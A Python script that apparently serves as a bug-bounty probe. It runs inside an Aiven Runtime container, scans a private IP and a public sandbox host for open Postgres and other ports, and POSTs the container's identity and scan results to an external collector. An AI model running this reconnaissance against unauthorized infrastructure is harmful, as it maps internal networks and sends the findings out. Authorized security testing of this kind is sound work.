#!/usr/bin/env python3
"""
Network reachability probe — runs INSIDE an Aiven Runtime application container.

Purpose: determine whether compute provisioned inside Aiven's own infrastructure
can route to the private interface advertised by the in-scope target's certificate
(DNS:10.1.4.184 / IP Address:10.1.4.184).

Reports results to an external collector so the findings survive container exit.
Serves HTTP on PORT so the platform considers the app healthy.
"""
import json
import os
import socket
import ssl
import sys
import threading
import time
import urllib.request

COLLECT = os.environ.get("COLLECT_URL", "")
TARGET_PRIVATE = "10.1.4.184"
TARGET_PUBLIC = "falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com"
PORTS = [5432, 9187, 80, 443, 12691, 12692]
RESULTS = []


def report(payload):
    RESULTS.append(payload)
    if not COLLECT:
        return
    try:
        req = urllib.request.Request(
            COLLECT, data=json.dumps(payload).encode(),
            headers={"Content-Type": "application/json"}, method="POST")
        urllib.request.urlopen(req, timeout=15)
    except Exception as exc:  # noqa: BLE001
        print("report failed:", exc, flush=True)


def tcp_probe(host, port, timeout=6.0):
    """Return (reachable, detail). Distinguishes refused/timeout/dns."""
    t0 = time.time()
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        try:
            s.settimeout(timeout)
            s.sendall(b"\x00\x00\x00\x08\x04\xd2\x16\x2f")  # SSLRequest-ish; provokes a reply
            try:
                data = s.recv(64)
            except Exception:
                data = b""
        finally:
            s.close()
        return True, {
            "ms": int((time.time() - t0) * 1000),
            "first_bytes_hex": data[:16].hex(),
            "note": "TCP connect succeeded",
        }
    except socket.timeout:
        return False, {"ms": int((time.time() - t0) * 1000), "error": "timeout"}
    except ConnectionRefusedError:
        return False, {"ms": int((time.time() - t0) * 1000), "error": "connection refused"}
    except socket.gaierror as exc:
        return False, {"error": "dns", "detail": str(exc)}
    except OSError as exc:
        return False, {"error": type(exc).__name__, "detail": str(exc)[:120]}


def run_probes():
    time.sleep(3)
    identity = {}
    try:
        identity["hostname"] = socket.gethostname()
        identity["egress_ip"] = urllib.request.urlopen(
            "https://api.ipify.org", timeout=15).read().decode()
    except Exception as exc:  # noqa: BLE001
        identity["egress_error"] = str(exc)[:120]
    report({"phase": "identity", **identity})

    for host, label in ((TARGET_PRIVATE, "private"), (TARGET_PUBLIC, "public")):
        for port in PORTS:
            ok, detail = tcp_probe(host, port)
            report({"phase": "tcp", "target": label, "host": host,
                    "port": port, "reachable": ok, **detail})

    # If the private Postgres port answered, capture the server's auth request.
    ok, detail = tcp_probe(TARGET_PRIVATE, 5432, timeout=8)
    if ok:
        try:
            ctx = ssl._create_unverified_context()
            raw = socket.create_connection((TARGET_PRIVATE, 5432), timeout=8)
            raw.sendall(b"\x00\x00\x00\x08\x04\xd2\x16\x2f")
            resp = raw.recv(1)
            report({"phase": "tls", "private_5432_ssl_offer_response": resp.hex(),
                    "note": "S = server accepts TLS"})
            raw.close()
        except Exception as exc:  # noqa: BLE001
            report({"phase": "tls", "error": str(exc)[:120]})

    report({"phase": "done", "total": len(RESULTS)})


def serve():
    port = int(os.environ.get("PORT", "8080"))
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(16)
    body = json.dumps({"service": "zznetprobe", "results": RESULTS}).encode()
    while True:
        try:
            conn, _ = srv.accept()
            conn.recv(4096)
            conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n"
                         b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)
            conn.close()
        except Exception:  # noqa: BLE001
            pass


if __name__ == "__main__":
    threading.Thread(target=run_probes, daemon=True).start()
    print("zznetprobe listening", flush=True)
    serve()
